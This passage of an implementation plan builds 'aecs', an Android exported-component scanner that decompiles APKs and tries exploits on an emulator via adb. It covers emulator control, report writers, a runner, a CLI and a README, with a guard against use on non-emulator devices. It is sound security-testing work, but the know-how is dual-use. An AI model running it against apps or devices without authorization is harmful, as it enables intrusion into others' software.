                r = ctx.deliver(cmd("start-service", action))
                text = r.out + r.err
                if any(m in text for m in BACKGROUND_MARKERS):
                    r = ctx.deliver(cmd("start-foreground-service", action))
                    text = r.out + r.err
                outputs.append(text)
            return outputs

        finding = state_change(cand, ctx, send, probes)
        if unsupported:
            finding.notes.append(f"cannot set via am: {', '.join(unsupported)}")
        return finding
```

- [ ] **Step 4: Run tests to verify they pass**

Run: `uv run pytest tests/test_receiver_service.py -v`
Expected: 7 passed.

- [ ] **Step 5: Run the whole suite**

Run: `uv run pytest -q`
Expected: all tests pass.

- [ ] **Step 6: Commit**

```bash
git add aecs/plugins tests/test_receiver_service.py
git commit -m "feat: receiver and service plugins with data-dir state diff"
```

---

### Task 10: Emulator and device management

**Files:**
- Create: `aecs/device/emulator.py`
- Test: `tests/test_emulator.py`

**Interfaces:**
- Consumes: `aecs.proc.run` (Task 1); `Executor`, `AdbExecutor` (Task 6).
- Produces: `DeviceError`; `SNAPSHOT = "aecs-clean"`; `list_devices(adb_path) -> list[str]`; `pick_serial(adb_path, requested: str|None) -> str`; `boot_avd(emulator_path, adb_path, avd, timeout=300, sleep=time.sleep, popen=subprocess.Popen) -> str`; `wait_boot(ex, timeout=300, sleep=time.sleep)`; `is_emulator(ex) -> bool`; `prepare_shell(ex, sleep=time.sleep)`; `reset_to_clean(ex, sleep=time.sleep)`; `restore(ex, sleep=time.sleep)`; `install(ex, apks: list[Path])`; `launch(ex, package)`; `uninstall(ex, package)`.

- [ ] **Step 1: Write the failing tests**

`tests/test_emulator.py`:
```python
from pathlib import Path

import pytest

from aecs.device import emulator as mod
from aecs.proc import Result
from tests.fakes import FakeExecutor

NOSLEEP = {"sleep": lambda s: None}


def _devices(monkeypatch, out):
    monkeypatch.setattr(mod, "run", lambda cmd, timeout=120: Result(cmd, 0, out, ""))


def test_list_and_pick(monkeypatch):
    _devices(monkeypatch, "List of devices attached\nemulator-5554\tdevice\nABC\tdevice\nX\toffline\n")
    assert mod.list_devices("adb") == ["emulator-5554", "ABC"]
    assert mod.pick_serial("adb", None) == "emulator-5554"
    assert mod.pick_serial("adb", "ABC") == "ABC"
    with pytest.raises(mod.DeviceError):
        mod.pick_serial("adb", "nope")


def test_pick_requires_one_emulator(monkeypatch):
    _devices(monkeypatch, "List of devices attached\n")
    with pytest.raises(mod.DeviceError, match="--avd"):
        mod.pick_serial("adb", None)
    _devices(monkeypatch, "List of devices attached\nemulator-5554\tdevice\nemulator-5556\tdevice\n")
    with pytest.raises(mod.DeviceError, match="--device"):
        mod.pick_serial("adb", None)


def test_is_emulator_checks_both_props():
    assert mod.is_emulator(FakeExecutor({"getprop ro.kernel.qemu": "1"}))
    assert mod.is_emulator(FakeExecutor({"getprop ro.boot.qemu": "1\n"}))
    assert not mod.is_emulator(FakeExecutor())


def test_wait_boot_times_out():
    with pytest.raises(mod.DeviceError):
        mod.wait_boot(FakeExecutor(), timeout=4, **NOSLEEP)
    mod.wait_boot(FakeExecutor({"getprop sys.boot_completed": "1"}), **NOSLEEP)


def test_prepare_shell_unroots_and_checks_su():
    fake = FakeExecutor({"shell: id -u": ["0", "2000"], "root: id -u": "0",
                         "getprop sys.boot_completed": "1"})
    mod.prepare_shell(fake, **NOSLEEP)
    assert "adb: unroot" in fake.calls


def test_prepare_shell_without_su_fails():
    fake = FakeExecutor({"shell: id -u": "2000", "root: id -u": "su: not found"})
    with pytest.raises(mod.DeviceError, match="Google APIs"):
        mod.prepare_shell(fake, **NOSLEEP)


def test_reset_saves_then_loads():
    fake = FakeExecutor({"getprop sys.boot_completed": "1"})
    mod.reset_to_clean(fake, **NOSLEEP)
    assert "adb: emu avd snapshot save aecs-clean" in fake.calls
    fake = FakeExecutor({"snapshot list": "ID TAG\naecs-clean\nOK", "getprop sys.boot_completed": "1"})
    mod.reset_to_clean(fake, **NOSLEEP)
    assert "adb: emu avd snapshot load aecs-clean" in fake.calls


def test_install_single_split_and_failure():
    fake = FakeExecutor({"install": "Success"})
    mod.install(fake, [Path("a.apk")])
    mod.install(fake, [Path("base.apk"), Path("split.apk")])
    assert fake.calls[0].startswith("adb: install -r -t")
    assert fake.calls[1].startswith("adb: install-multiple -r -t")
    with pytest.raises(mod.DeviceError, match="NO_MATCHING_ABIS"):
        mod.install(FakeExecutor({"install": "Failure [INSTALL_FAILED_NO_MATCHING_ABIS]"}), [Path("a.apk")])
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `uv run pytest tests/test_emulator.py -v`
Expected: FAIL with `ModuleNotFoundError: No module named 'aecs.device.emulator'`.

- [ ] **Step 3: Implement**

`aecs/device/emulator.py`:
```python
from __future__ import annotations

import subprocess
import time
from pathlib import Path

from aecs.device.executor import AdbExecutor, Executor
from aecs.proc import run

SNAPSHOT = "aecs-clean"


class DeviceError(RuntimeError):
    pass


def list_devices(adb_path: str) -> list[str]:
    out = run([adb_path, "devices"]).out
    return [line.split()[0] for line in out.splitlines()[1:]
            if line.strip() and line.split()[-1] == "device"]


def pick_serial(adb_path: str, requested: str | None) -> str:
    devices = list_devices(adb_path)
    if requested:
        if requested not in devices:
            raise DeviceError(f"device {requested} not connected (connected: {devices or 'none'})")
        return requested
    emulators = [d for d in devices if d.startswith("emulator-")]
    if not emulators:
        raise DeviceError("no running emulator; start one or pass --avd NAME")
    if len(emulators) > 1:
        raise DeviceError(f"several emulators running ({', '.join(emulators)}); pass --device")
    return emulators[0]


def wait_boot(ex: Executor, timeout: float = 300, sleep=time.sleep) -> None:
    ex.adb(["wait-for-device"], timeout)
    for _ in range(max(1, int(timeout / 2))):
        if ex.shell(["getprop", "sys.boot_completed"]).out.strip() == "1":
            return
        sleep(2)
    raise DeviceError(f"device did not finish booting within {timeout}s")


def boot_avd(emulator_path: str, adb_path: str, avd: str, timeout: float = 300,
             sleep=time.sleep, popen=subprocess.Popen) -> str:
    before = set(list_devices(adb_path))
    popen([emulator_path, "-avd", avd, "-no-window", "-no-audio", "-no-boot-anim"],
          stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, start_new_session=True)
    for _ in range(max(1, int(timeout / 2))):
        new = [d for d in list_devices(adb_path) if d.startswith("emulator-") and d not in before]
        if new:
            wait_boot(AdbExecutor(adb_path, new[0]), timeout, sleep)
            return new[0]
        sleep(2)
    raise DeviceError(f"AVD {avd} did not appear in adb within {timeout}s")


def is_emulator(ex: Executor) -> bool:
    return any(ex.shell(["getprop", prop]).out.strip() == "1"
               for prop in ("ro.kernel.qemu", "ro.boot.qemu"))


def prepare_shell(ex: Executor, sleep=time.sleep) -> None:
    """Payloads must run as uid 2000; evidence reads need `su 0`."""
    if ex.shell(["id", "-u"]).out.strip() != "2000":
        ex.adb(["unroot"])
        wait_boot(ex, sleep=sleep)
    if ex.shell(["id", "-u"]).out.strip() != "2000":
        raise DeviceError("adb shell is not running as uid 2000 (shell)")
    if ex.root_shell(["id", "-u"]).out.strip() != "0":
        raise DeviceError("`su 0` is unavailable on this device: use a Google APIs "
                          "(not Google Play) system image")


def reset_to_clean(ex: Executor, sleep=time.sleep) -> None:
    if SNAPSHOT in ex.adb(["emu", "avd", "snapshot", "list"]).out:
        restore(ex, sleep)
    else:
        ex.adb(["emu", "avd", "snapshot", "save", SNAPSHOT], timeout=300)


def restore(ex: Executor, sleep=time.sleep) -> None:
    ex.adb(["emu", "avd", "snapshot", "load", SNAPSHOT], timeout=300)
    wait_boot(ex, sleep=sleep)


def install(ex: Executor, apks: list[Path]) -> None:
    verb = "install" if len(apks) == 1 else "install-multiple"
    r = ex.adb([verb, "-r", "-t", *map(str, apks)], timeout=600)
    if "Success" not in r.out:
        raise DeviceError(f"install failed: {(r.out + r.err).strip()[-500:]}")


def launch(ex: Executor, package: str) -> None:
    ex.shell(["monkey", "-p", package, "-c", "android.intent.category.LAUNCHER", "1"])


def uninstall(ex: Executor, package: str) -> None:
    ex.adb(["uninstall", package])
```

- [ ] **Step 4: Run tests to verify they pass**

Run: `uv run pytest tests/test_emulator.py -v`
Expected: 8 passed.

- [ ] **Step 5: Commit**

```bash
git add aecs/device/emulator.py tests/test_emulator.py
git commit -m "feat: emulator selection, snapshot reset, uid checks, install"
```

---

### Task 11: Report writers

**Files:**
- Create: `aecs/report/writers.py`
- Test: `tests/test_writers.py`

**Interfaces:**
- Consumes: `Finding`, `Status`, `ComponentType` (Task 1).
- Produces: `ORDER: list[Status]`; `sort_findings(findings) -> list[Finding]`; `write_json(findings, path: Path, meta: dict)`; `write_markdown(findings, path: Path, meta: dict)`. `meta` keys: `package`, `sha256`, `scanned_at`, `exploit` (bool).

- [ ] **Step 1: Write the failing tests**

`tests/test_writers.py`:
```python
import json

from aecs.report.models import ComponentType, Finding, Status
from aecs.report.writers import sort_findings, write_json, write_markdown

META = {"package": "com.t", "sha256": "ab" * 32, "scanned_at": "2026-12-12T10:00:00", "exploit": True}


def _f(fid, status, **kw):
    return Finding(id=fid, component="com.t.A", component_type=ComponentType.ACTIVITY,
                   check="direct-launch", status=status, effective_permission=None,
                   protection_level="none", **kw)


def test_sort_puts_confirmed_first():
    fs = [_f("1", Status.ERROR), _f("2", Status.CANDIDATE), _f("3", Status.CONFIRMED)]
    assert [f.id for f in sort_findings(fs)] == ["3", "2", "1"]


def test_json_and_markdown(tmp_path):
    fs = [_f("001-direct-launch", Status.CONFIRMED, delivered_as="shell (uid 2000)",
             replay=["adb shell 'am start -W -n com.t/com.t.A'"],
             evidence=["evidence/001/screen.png"], notes=["reachable"])]
    write_json(fs, tmp_path / "findings.json", META)
    data = json.loads((tmp_path / "findings.json").read_text())
    assert data["package"] == "com.t" and data["findings"][0]["status"] == "confirmed"
    write_markdown(fs, tmp_path / "findings.md", META)
    md = (tmp_path / "findings.md").read_text()
    assert "## 001-direct-launch [confirmed] direct-launch: com.t.A" in md
    assert "```sh\nadb shell 'am start -W -n com.t/com.t.A'\n```" in md
    assert "re-verify from an unprivileged app" in md
    assert "[evidence/001/screen.png](evidence/001/screen.png)" in md
    assert "confirmed: 1" in md
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `uv run pytest tests/test_writers.py -v`
Expected: FAIL with `ModuleNotFoundError: No module named 'aecs.report.writers'`.

- [ ] **Step 3: Implement**

`aecs/report/writers.py`:
```python
from __future__ import annotations

import json
from collections import Counter
from pathlib import Path

from aecs.report.models import Finding, Status

ORDER = [Status.CONFIRMED, Status.CANDIDATE, Status.CRASH, Status.BLOCKED,
         Status.REQUIRES_PRIVILEGED, Status.ERROR]


def sort_findings(findings: list[Finding]) -> list[Finding]:
    return sorted(findings, key=lambda f: (ORDER.index(f.status), f.component, f.check))


def write_json(findings: list[Finding], path: Path, meta: dict) -> None:
    payload = {**meta, "findings": [f.to_dict() for f in sort_findings(findings)]}
    path.write_text(json.dumps(payload, indent=2), encoding="utf-8")


def write_markdown(findings: list[Finding], path: Path, meta: dict) -> None:
    counts = Counter(f.status for f in findings)
    lines = [
        f"# aecs findings: {meta['package']}",
        "",
        f"APK sha256: `{meta['sha256']}`  ",
        f"Scanned: {meta['scanned_at']}  ",
        f"Exploitation: {'on' if meta['exploit'] else 'off (--no-exploit)'}",
        "",
        "Counts: " + ", ".join(f"{s.value}: {counts[s]}" for s in ORDER if counts[s]),
        "",
    ]
    for f in sort_findings(findings):
        lines += [
            f"## {f.id} [{f.status.value}] {f.check}: {f.component}",
            "",
            f"- Type: {f.component_type.value}",
            f"- Effective permission: {f.effective_permission or 'none'} ({f.protection_level})",
        ]
        if f.delivered_as:
            lines.append(f"- Delivered as: {f.delivered_as}; re-verify from an unprivileged app before reporting")
        lines += [f"- {note}" for note in f.notes]
        if f.evidence:
            lines.append("- Evidence: " + ", ".join(f"[{e}]({e})" for e in f.evidence))
        if f.replay:
            lines += ["", "```sh", *f.replay, "```"]
        lines.append("")
    path.write_text("\n".join(lines), encoding="utf-8")
```

- [ ] **Step 4: Run tests to verify they pass**

Run: `uv run pytest tests/test_writers.py -v`
Expected: 2 passed.

- [ ] **Step 5: Commit**

```bash
git add aecs/report/writers.py tests/test_writers.py
git commit -m "feat: findings.json and findings.md writers"
```

---

### Task 12: Runner

**Files:**
- Create: `aecs/runner.py`
- Test: `tests/test_runner.py`

**Interfaces:**
- Consumes: everything above: `decompile`, `pick_base_apk`, `parse_manifest`, `read_target_sdk`, `annotate`, `CodeIndex`, the four plugins, `AdbExecutor`, `EvidenceCollector`, emulator functions, `ExploitContext`, `Options`, writers, `set_log`, `require`.
- Produces: `PLUGINS: dict[ComponentType, Plugin]`; `ScanConfig(apk, out, work=Path(".aecs-cache"), device=None, avd=None, exploit=True, allow_writes=False, canary_url=None, own_device=False)`; `StaticResult(package, sha256, components, code)`; `static_phase(base_apk, work) -> StaticResult`; `detect_all(components, code, plugins=PLUGINS) -> list[Candidate]`; `exploit_all(cands, make_ctx: Callable[[str], ExploitContext] | None, plugins=PLUGINS, exploit=True, relaunch=lambda: None) -> list[Finding]`; `scan(cfg: ScanConfig) -> Path` (the run directory).

- [ ] **Step 1: Write the failing tests**

`tests/test_runner.py`:
```python
from aecs.report.models import NO_PERM, Candidate, ComponentType, Status
from aecs.runner import detect_all, exploit_all
from tests.fakes import FakeExecutor, comp, make_ctx

CRASH_LOG = ("E AndroidRuntime: FATAL EXCEPTION: main\n"
             "E AndroidRuntime: Process: com.t, PID: 1\nE AndroidRuntime: java.lang.RuntimeException\n")


class FakePlugin:
    component_type = ComponentType.ACTIVITY

    def __init__(self, status=Status.CONFIRMED, boom=False):
        self.status, self.boom, self.exploited = status, boom, []

    def detect(self, c, code):
        return [Candidate(c, "check", NO_PERM)]

    def exploit(self, cand, ctx):
        self.exploited.append(cand)
        if self.boom:
            raise RuntimeError("kaput")
        return ctx.finding(cand, self.status)


def _run(tmp_path, plugin, cands, fake=None, exploit=True):
    fake = fake or FakeExecutor()
    relaunched = []
    findings = exploit_all(cands, lambda fid: make_ctx(fake, tmp_path, finding_id=fid),
                           plugins={ComponentType.ACTIVITY: plugin}, exploit=exploit,
                           relaunch=lambda: relaunched.append(1))
    return findings, relaunched


def test_detect_all_uses_plugin_per_type():
    cands = detect_all([comp()], None, plugins={ComponentType.ACTIVITY: FakePlugin()})
    assert [c.check for c in cands] == ["check"]


def test_final_status_and_no_exploit_skip_plugin(tmp_path):
    plugin = FakePlugin()
    fixed = Candidate(comp(), "a", NO_PERM, final_status=Status.REQUIRES_PRIVILEGED)
    (f,), _ = _run(tmp_path, plugin, [fixed])
    assert f.status is Status.REQUIRES_PRIVILEGED and plugin.exploited == []
    (g,), _ = _run(tmp_path, plugin, [Candidate(comp(), "b", NO_PERM)], exploit=False)
    assert g.status is Status.CANDIDATE and "static only (--no-exploit)" in g.notes
    assert g.id == "001-b"


def test_plugin_exception_becomes_error(tmp_path):
    (f,), _ = _run(tmp_path, FakePlugin(boom=True), [Candidate(comp(), "c", NO_PERM)])
    assert f.status is Status.ERROR and "RuntimeError: kaput" in f.notes


def test_crash_marks_and_relaunches(tmp_path):
    fake = FakeExecutor({"logcat -d": CRASH_LOG})
    (f,), relaunched = _run(tmp_path, FakePlugin(Status.CANDIDATE), [Candidate(comp(), "c", NO_PERM)], fake)
    assert f.status is Status.CRASH and relaunched == [1]
    assert any(e.endswith("crash.txt") for e in f.evidence)


def test_crash_overrides_confirmed(tmp_path):
    fake = FakeExecutor({"logcat -d": CRASH_LOG})
    (f,), _ = _run(tmp_path, FakePlugin(Status.CONFIRMED), [Candidate(comp(), "c", NO_PERM)], fake)
    assert f.status is Status.CRASH
    assert any("crashed" in n for n in f.notes)
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `uv run pytest tests/test_runner.py -v`
Expected: FAIL with `ModuleNotFoundError: No module named 'aecs.runner'`.

- [ ] **Step 3: Implement**

`aecs/runner.py`:
```python
from __future__ import annotations

import time
from dataclasses import dataclass
from pathlib import Path
from typing import Callable

from aecs.device import emulator
from aecs.device.emulator import DeviceError
from aecs.device.evidence import EvidenceCollector
from aecs.device.executor import AdbExecutor
from aecs.plugins.activity import ActivityPlugin
from aecs.plugins.base import ExploitContext, Options, Plugin
from aecs.plugins.provider import ProviderPlugin
from aecs.plugins.receiver import ReceiverPlugin
from aecs.plugins.service import ServicePlugin
from aecs.proc import set_log
from aecs.report.models import Candidate, Component, ComponentType, Finding, Status
from aecs.report.writers import write_json, write_markdown
from aecs.static.code import CodeIndex
from aecs.static.decompile import decompile, pick_base_apk
from aecs.static.manifest import parse_manifest, read_target_sdk
from aecs.static.permissions import annotate
from aecs.tools import require

PLUGINS: dict[ComponentType, Plugin] = {
    ComponentType.ACTIVITY: ActivityPlugin(),
    ComponentType.PROVIDER: ProviderPlugin(),
    ComponentType.RECEIVER: ReceiverPlugin(),
    ComponentType.SERVICE: ServicePlugin(),
}
APP_SETTLE_SECONDS = 5


@dataclass
class ScanConfig:
    apk: Path
    out: Path
    work: Path = Path(".aecs-cache")
    device: str | None = None
    avd: str | None = None
    exploit: bool = True
    allow_writes: bool = False
    canary_url: str | None = None
    own_device: bool = False


@dataclass
class StaticResult:
    package: str
    sha256: str
    components: list[Component]
    code: CodeIndex


def static_phase(base_apk: Path, work: Path) -> StaticResult:
    d = decompile(base_apk, work)
    m = parse_manifest(d.manifest, read_target_sdk(d.apktool_yml))
    annotate(m.components, m.declared_permissions)
    return StaticResult(m.package, d.sha256, [c for c in m.components if c.exported],
                        CodeIndex(d.sources_dir))


def detect_all(components: list[Component], code: CodeIndex,
               plugins: dict[ComponentType, Plugin] = PLUGINS) -> list[Candidate]:
    out: list[Candidate] = []
    for c in components:
        out += plugins[c.type].detect(c, code)
    return out


def exploit_all(cands: list[Candidate], make_ctx: Callable[[str], ExploitContext] | None,
                plugins: dict[ComponentType, Plugin] = PLUGINS, exploit: bool = True,
                relaunch: Callable[[], None] = lambda: None) -> list[Finding]:
    findings: list[Finding] = []
    for i, cand in enumerate(cands, 1):
        fid = f"{i:03d}-{cand.check}"
        if cand.final_status is not None or not exploit or make_ctx is None:
            notes = [] if cand.final_status is not None else ["static only (--no-exploit)"]
            findings.append(Finding.from_candidate(fid, cand, cand.final_status or Status.CANDIDATE, notes=notes))
            continue
        ctx = make_ctx(fid)
        ctx.evidence.clear_logcat()
        try:
            finding = plugins[cand.component.type].exploit(cand, ctx)
        except Exception as e:  # one broken check must not stop the scan
            finding = ctx.finding(cand, Status.ERROR, [f"{type(e).__name__}: {e}"])
        crash = ctx.evidence.crash(ctx.evidence.logcat())
        if crash:
            rel = ctx.save("crash.txt", crash)
            finding.status = Status.CRASH
            finding.notes.append("target crashed during this check; see crash.txt")
            if rel not in finding.evidence:
                finding.evidence.append(rel)
            relaunch()
        findings.append(finding)
    return findings


def _device_findings(cfg: ScanConfig, cands: list[Candidate], package: str,
                     apks: list[Path], run_dir: Path) -> list[Finding]:
    adb = require("adb")
    if cfg.avd and not cfg.device and not [d for d in emulator.list_devices(adb) if d.startswith("emulator-")]:
        serial = emulator.boot_avd(require("emulator"), adb, cfg.avd)
    else:
        serial = emulator.pick_serial(adb, cfg.device)
    ex = AdbExecutor(adb, serial)
    emulator.wait_boot(ex)
    is_emu = emulator.is_emulator(ex)
    if not is_emu and not cfg.own_device:
        raise DeviceError("refusing to exploit on a device that is not an emulator; "
                          "pass --i-own-this-device if you own it")
    if is_emu:
        emulator.reset_to_clean(ex)
    try:
        emulator.prepare_shell(ex)
        emulator.install(ex, apks)
        emulator.launch(ex, package)
        time.sleep(APP_SETTLE_SECONDS)
        evidence = EvidenceCollector(ex, package)
        noisy = evidence.noisy_files()
        options = Options(allow_writes=cfg.allow_writes, canary_url=cfg.canary_url)
        return exploit_all(
            cands,
            lambda fid: ExploitContext(finding_id=fid, executor=ex, evidence=evidence, package=package,
                                       run_dir=run_dir, options=options, noisy=noisy),
            relaunch=lambda: emulator.launch(ex, package))
    finally:
        emulator.uninstall(ex, package)
        if is_emu:
            emulator.restore(ex)


def scan(cfg: ScanConfig) -> Path:
    stamp = time.strftime("%Y%m%d-%H%M%S")
    cfg.out.mkdir(parents=True, exist_ok=True)
    pending_log = cfg.out / f".run-{stamp}.log"
    set_log(pending_log)
    run_dir: Path | None = None
    try:
        base, apks = pick_base_apk(cfg.apk)
        st = static_phase(base, cfg.work)
        run_dir = cfg.out / f"{st.package}-{stamp}"
        run_dir.mkdir(parents=True)
        cands = detect_all(st.components, st.code)
        if cfg.exploit:
            findings = _device_findings(cfg, cands, st.package, apks, run_dir)
        else:
            findings = exploit_all(cands, None, exploit=False)
        meta = {"package": st.package, "sha256": st.sha256,
                "scanned_at": time.strftime("%Y-%m-%dT%H:%M:%S"), "exploit": cfg.exploit}
        write_json(findings, run_dir / "findings.json", meta)
        write_markdown(findings, run_dir / "findings.md", meta)
        return run_dir
    finally:
        set_log(None)
        if pending_log.exists():
            pending_log.rename((run_dir or cfg.out) / ("run.log" if run_dir else f"failed-{stamp}.log"))
```

- [ ] **Step 4: Run tests to verify they pass**

Run: `uv run pytest tests/test_runner.py -v`
Expected: 5 passed.

- [ ] **Step 5: Commit**

```bash
git add aecs/runner.py tests/test_runner.py
git commit -m "feat: runner wiring static, detection, device and reporting"
```

---

### Task 13: CLI and doctor

**Files:**
- Create: `aecs/doctor.py`, `aecs/cli.py`
- Modify: `README.md`
- Test: `tests/test_cli.py`

**Interfaces:**
- Consumes: `runner.scan`, `runner.ScanConfig` (Task 12); `find_tool` (Task 5); `DeviceError` (Task 10); `DecompileError` (Task 5); `ToolMissing`, `ProcTimeout` (Task 1).
- Produces: `aecs.doctor.Check(name, ok, detail)`, `run_checks(no_exploit: bool, find=find_tool, avd_root: Path = ~/.android/avd) -> list[Check]`; `aecs.cli.app` (typer) with `scan` and `doctor` commands.

- [ ] **Step 1: Write the failing tests**

`tests/test_cli.py`:
```python
from typer.testing import CliRunner

from aecs import cli, runner
from aecs.doctor import Check, run_checks

cli_runner = CliRunner()


def test_doctor_static_only_needs_three_tools(tmp_path):
    checks = run_checks(True, find=lambda n: f"/bin/{n}", avd_root=tmp_path)
    assert [c.name for c in checks] == ["apktool", "jadx", "java"]
    assert all(c.ok for c in checks)


def test_doctor_flags_play_store_only_avd(tmp_path):
    avd = tmp_path / "pixel.avd"
    avd.mkdir()
    (avd / "config.ini").write_text("image.sysdir.1=system-images/android-34/google_apis_playstore/arm64-v8a/\n")
    checks = {c.name: c for c in run_checks(False, find=lambda n: None, avd_root=tmp_path)}
    assert not checks["adb"].ok and "sdkmanager" in checks["adb"].detail
    assert not checks["avd"].ok and "Google Play" in checks["avd"].detail


def test_doctor_accepts_google_apis_avd(tmp_path):
    avd = tmp_path / "aecs.avd"
    avd.mkdir()
    (avd / "config.ini").write_text("image.sysdir.1=system-images/android-34/google_apis/arm64-v8a/\n")
    checks = {c.name: c for c in run_checks(False, find=lambda n: f"/bin/{n}", avd_root=tmp_path)}
    assert checks["avd"].ok and checks["avd"].detail == "aecs"


def test_doctor_command_exit_code(monkeypatch):
    monkeypatch.setattr(cli, "run_checks", lambda no_exploit: [Check("adb", False, "missing")])
    result = cli_runner.invoke(cli.app, ["doctor"])
    assert result.exit_code == 1 and "[missing] adb" in result.output


def test_scan_builds_config(tmp_path, monkeypatch):
    apk = tmp_path / "a.apk"
    apk.write_bytes(b"x")
    seen = []
    monkeypatch.setattr(runner, "scan", lambda cfg: seen.append(cfg) or tmp_path / "run")
    result = cli_runner.invoke(cli.app, ["scan", str(apk), "--no-exploit", "--out", str(tmp_path / "o")])
    assert result.exit_code == 0, result.output
    assert not seen[0].exploit and seen[0].out == tmp_path / "o"
    assert "results:" in result.output


def test_scan_reports_known_errors(tmp_path, monkeypatch):
    apk = tmp_path / "a.apk"
    apk.write_bytes(b"x")

    def boom(cfg):
        raise runner.DeviceError("no running emulator; start one or pass --avd NAME")

    monkeypatch.setattr(runner, "scan", boom)
    result = cli_runner.invoke(cli.app, ["scan", str(apk)])
    assert result.exit_code == 2 and "no running emulator" in result.output
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `uv run pytest tests/test_cli.py -v`
Expected: FAIL with `ImportError: cannot import name 'cli' from 'aecs'`.

- [ ] **Step 3: Implement**

`aecs/doctor.py`:
```python
from __future__ import annotations

import re
from dataclasses import dataclass
from pathlib import Path

from aecs.tools import find_tool

IMAGE = "system-images;android-34;google_apis;arm64-v8a"
HINTS = {
    "apktool": "brew install apktool",
    "jadx": "brew install jadx",
    "java": "brew install openjdk@21",
    "adb": ("brew install --cask android-commandlinetools && sdkmanager 'platform-tools' "
            "&& export ANDROID_HOME=/opt/homebrew/share/android-commandlinetools"),
    "emulator": f"sdkmanager 'emulator' '{IMAGE}'",
}
AVD_HINT = f"avdmanager create avd -n aecs -k '{IMAGE}'"
PLAY_RE = re.compile(r"google_apis_playstore|PlayStore\.enabled\s*=\s*(true|yes)", re.I)


@dataclass
class Check:
    name: str
    ok: bool
    detail: str


def _avd_check(avd_root: Path) -> Check:
    inis = sorted(avd_root.glob("*.avd/config.ini")) if avd_root.is_dir() else []
    usable = [ini.parent.name.removesuffix(".avd") for ini in inis
              if not PLAY_RE.search(ini.read_text(errors="replace"))]
    if usable:
        return Check("avd", True, ", ".join(usable))
    if inis:
        return Check("avd", False, f"only Google Play images found (no `su`); create one: {AVD_HINT}")
    return Check("avd", False, f"no AVD found; create one: {AVD_HINT}")


def run_checks(no_exploit: bool, find=find_tool,
               avd_root: Path = Path.home() / ".android" / "avd") -> list[Check]:
    names = ["apktool", "jadx", "java"] + ([] if no_exploit else ["adb", "emulator"])
    checks = []
    for name in names:
        path = find(name)
        checks.append(Check(name, path is not None, path or f"missing: {HINTS[name]}"))
    if not no_exploit:
        checks.append(_avd_check(avd_root))
    return checks
```

`aecs/cli.py`:
```python
from __future__ import annotations

from pathlib import Path
from typing import Annotated, Optional

import typer

from aecs import runner
from aecs.device.emulator import DeviceError
from aecs.doctor import run_checks
from aecs.proc import ProcTimeout, ToolMissing
from aecs.static.decompile import DecompileError

app = typer.Typer(no_args_is_help=True, add_completion=False,
                  help="Scan an APK's exported components and try to exploit them on an emulator.")


@app.command()
def scan(
    apk: Annotated[Path, typer.Argument(exists=True, help="APK file, or a directory of split APKs")],
    device: Annotated[Optional[str], typer.Option("--device", "-s", help="adb serial")] = None,
    avd: Annotated[Optional[str], typer.Option(help="boot this AVD if no emulator is running")] = None,
    no_exploit: Annotated[bool, typer.Option("--no-exploit", help="static analysis only")] = False,
    allow_writes: Annotated[bool, typer.Option(
        "--allow-writes", help="allow inserting and deleting one marker row per provider")] = False,
    canary_url: Annotated[Optional[str], typer.Option(help="URL you control, for WebView checks")] = None,
    out: Annotated[Path, typer.Option(help="results directory")] = Path("results"),
    work: Annotated[Path, typer.Option(help="decompilation cache")] = Path(".aecs-cache"),
    i_own_this_device: Annotated[bool, typer.Option(
        "--i-own-this-device", help="allow exploitation on a device that is not an emulator")] = False,
) -> None:
    """Decompile APK, detect exported-component issues, and (unless --no-exploit) try them on a device."""
    cfg = runner.ScanConfig(apk=apk, out=out, work=work, device=device, avd=avd,
                            exploit=not no_exploit, allow_writes=allow_writes,
                            canary_url=canary_url, own_device=i_own_this_device)
    try:
        run_dir = runner.scan(cfg)
    except (ToolMissing, DeviceError, DecompileError, ProcTimeout, ValueError) as e:
        typer.echo(f"error: {e}", err=True)
        raise typer.Exit(2)
    typer.echo(f"results: {run_dir}")


@app.command()
def doctor(
    no_exploit: Annotated[bool, typer.Option("--no-exploit", help="only check what static analysis needs")] = False,
) -> None:
    """Check that the tools aecs needs are installed."""
    checks = run_checks(no_exploit)
    for c in checks:
        typer.echo(f"[{'ok' if c.ok else 'missing'}] {c.name}: {c.detail}")
    raise typer.Exit(0 if all(c.ok for c in checks) else 1)
```

`README.md` (replace contents):
````markdown
# android-exported-component-scanner2

`aecs` decompiles an Android APK, lists its exported components, flags the ones
that look vulnerable, and tries to exploit them on an Android emulator through
adb. Each finding comes with evidence and the exact adb commands to replay it.

Use it only on apps you are authorized to test.

## Setup

```sh
uv sync
uv run aecs doctor          # lists anything missing, with install commands
```

Exploitation needs the Android SDK platform-tools, the emulator, and an AVD
built from a **Google APIs** system image (not Google Play: it has no `su`).

## Usage

```sh
uv run aecs scan app.apk --no-exploit        # static analysis only
uv run aecs scan app.apk                     # uses the one running emulator
uv run aecs scan app.apk --avd aecs          # boots the AVD if nothing is running
uv run aecs scan splits_dir/ --allow-writes --canary-url https://your-canary.example/
```

Results land in `results/<package>-<timestamp>/`: `findings.md`,
`findings.json`, `evidence/`, and `run.log`.

## Statuses

| Status | Meaning |
|---|---|
| `confirmed` | Exploited on the device, with evidence |
| `candidate` | Static signal only, an adb limitation, or needs human judgment |
| `blocked` | The system denied the attempt |
| `requires-privileged` | Protected by a signature/system permission |
| `crash` | The app crashed during the check (not confirmed impact) |
| `error` | The check itself failed |

Payloads are sent as the adb shell user (uid 2000), which holds permissions a
normal app does not. Re-verify every `confirmed` finding from an unprivileged
app before reporting it.

## Tests

```sh
uv run pytest                 # unit tests
uv run pytest -m device       # builds testapp/ and scans it on a running emulator
```
````

- [ ] **Step 4: Run tests to verify they pass**

Run: `uv run pytest tests/test_cli.py -v`
Expected: 6 passed.

Run: `uv run aecs --help`
Expected: usage text listing `scan` and `doctor`.

- [ ] **Step 5: Run the whole suite**

Run: `uv run pytest -q`
Expected: all tests pass.

- [ ] **Step 6: Commit**

```bash
git add aecs/doctor.py aecs/cli.py README.md tests/test_cli.py
git commit -m "feat: aecs CLI with scan and doctor commands"
```

---

### Task 14: Vulnerable test app and device integration test

**Files:**
- Create: `testapp/settings.gradle`, `testapp/build.gradle`, `testapp/gradle.properties`, `testapp/app/build.gradle`, `testapp/app/src/main/AndroidManifest.xml`, `testapp/app/src/main/java/com/aecs/testapp/*.java` (13 classes), Gradle wrapper files
- Test: `tests/test_integration_testapp.py`

